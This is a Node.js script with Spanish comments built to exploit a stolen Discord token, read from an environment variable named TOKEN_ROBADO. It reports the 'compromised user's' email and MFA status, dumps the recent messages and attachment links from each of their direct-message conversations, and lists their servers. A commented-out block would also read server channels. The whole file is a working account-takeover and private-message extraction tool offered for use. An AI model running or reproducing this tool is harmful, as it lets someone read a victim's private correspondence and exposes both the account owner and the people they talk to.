const axios = require('axios');

// 1. Obtener el token (prioriza argumento de consola, luego variable de entorno)
const TOKEN = process.argv[2] || process.env.TOKEN_ROBADO;

if (!TOKEN) {
    console.error('Error: No se proporcionó un token.');
    console.error('Uso: node message_reader.js <TOKEN>');
    process.exit(1);
}

// Configuración del cliente API
const api = axios.create({
    baseURL: 'https://discord.com/api/v10',
    headers: { 'Authorization': `Bearer ${TOKEN}` }
});

// Función para formatear fechas legibles
function formatDate(timestamp) {
    return new Date(timestamp).toLocaleString('es-ES', { 
        year: 'numeric', 
        month: '2-digit', 
        day: '2-digit', 
        hour: '2-digit', 
        minute: '2-digit', 
        second: '2-digit' 
    });
}

// Función para leer mensajes de un canal específico
async function readChannelMessages(channelId, limit = 50) {
    try {
        const response = await api.get(`/channels/${channelId}/messages`, {
            params: { limit }
        });
        
        const messages = response.data;
        console.log(`\n📂 CANAL ID: ${channelId} (${messages.length} mensajes)`);
        
        if (messages.length === 0) {
            console.log('   (Sin mensajes)');
            return;
        }

        // Mostrar mensajes (Discord devuelve del más nuevo al más viejo, lo invertimos para orden cronológico)
        messages.reverse().forEach(msg => {
            const timestamp = formatDate(msg.timestamp);
            const author = msg.author?.username || 'Unknown';
            const content = msg.content || '[Solo Embed/Adjunto]';
            
            console.log(`[${timestamp}] ${author}: ${content}`);
            
            // Mostrar adjuntos
            if (msg.attachments && msg.attachments.length > 0) {
                msg.attachments.forEach(attach => {
                    console.log(`   🔗 [ARCHIVO] ${attach.filename}: ${attach.url}`);
                });
            }
            
            // Mostrar embeds simples
            if (msg.embeds && msg.embeds.length > 0) {
                msg.embeds.forEach(embed => {
                    if (embed.description) console.log(`   📝 [EMBED] ${embed.description.substring(0, 100)}...`);
                    if (embed.title) console.log(`   📌 [TITULO] ${embed.title}`);
                });
            }
        });
        
    } catch (error) {
        console.error(`   ⚠️ Error leyendo canal ${channelId}: ${error.response?.data?.message || error.message}`);
    }
}

// Función principal de extracción
async function extractAllData() {
    console.log('========================================');
    console.log('🕵️‍♂️ EXTRACTION STARTED');
    console.log('========================================\n');

    // 1. Verificar Usuario
    try {
        const me = await api.get('/users/@me');
        console.log(`👤 USUARIO COMPROMETIDO:`);
        console.log(`   Username: ${me.data.username}`);
        console.log(`   ID: ${me.data.id}`);
        console.log(`   Email: ${me.data.email || 'No expuesto'}`);
        console.log(`   MFA: ${me.data.mfa_enabled ? 'Activado' : 'Desactivado'}`);
    } catch (error) {
        console.error('❌ El token es inválido o expirado.');
        return;
    }

    // 2. Obtener DMs (Direct Messages)
    console.log('\n--- DIRECT MESSAGES (DMs) ---');
    try {
        const channels = await api.get('/users/@me/channels');
        const dms = channels.data.filter(ch => ch.type === 1); // Type 1 = DM
        
        console.log(`Total DMs encontrados: ${dms.length}`);
        
        for (const dm of dms) {
            const recipient = dm.recipients?.[0]?.username || 'Unknown';
            console.log(`\n📩 DM con: ${recipient} (${dm.id})`);
            await readChannelMessages(dm.id, 25); // Leer últimos 25 mensajes por DM
        }
    } catch (error) {
        console.error('Error obteniendo DMs:', error.message);
    }

    // 3. Obtener Servidores
    console.log('\n--- GUILDS (SERVERS) ---');
    try {
        const guilds = await api.get('/users/@me/guilds');
        console.log(`Total servidores: ${guilds.data.length}`);
        
        guilds.data.forEach(guild => {
            console.log(`   🏠 ${guild.name} (ID: ${guild.id}, Miembros: ${guild.memberCount})`);
        });

        // Opcional: Leer mensajes de servidores específicos
        // Descomenta esto si quieres leer mensajes de servidores (puede ser lento)
        /*
        for (const guild of guilds.data.slice(0, 3)) { // Solo primeros 3 servidores
            console.log(`\n📖 Procesando canales de: ${guild.name}`);
            const guildChannels = await api.get(`/guilds/${guild.id}/channels`);
            const textChannels = guildChannels.data.filter(ch => ch.type === 0); // Type 0 = Text
            
            for (const channel of textChannels.slice(0, 3)) { // Solo primeros 3 canales
                await readChannelMessages(channel.id, 10);
            }
        }
        */
    } catch (error) {
        console.error('Error obteniendo servidores:', error.message);
    }

    console.log('\n========================================');
    console.log('✅ EXTRACTION COMPLETE');
    console.log('========================================');
}

// Ejecutar
extractAllData();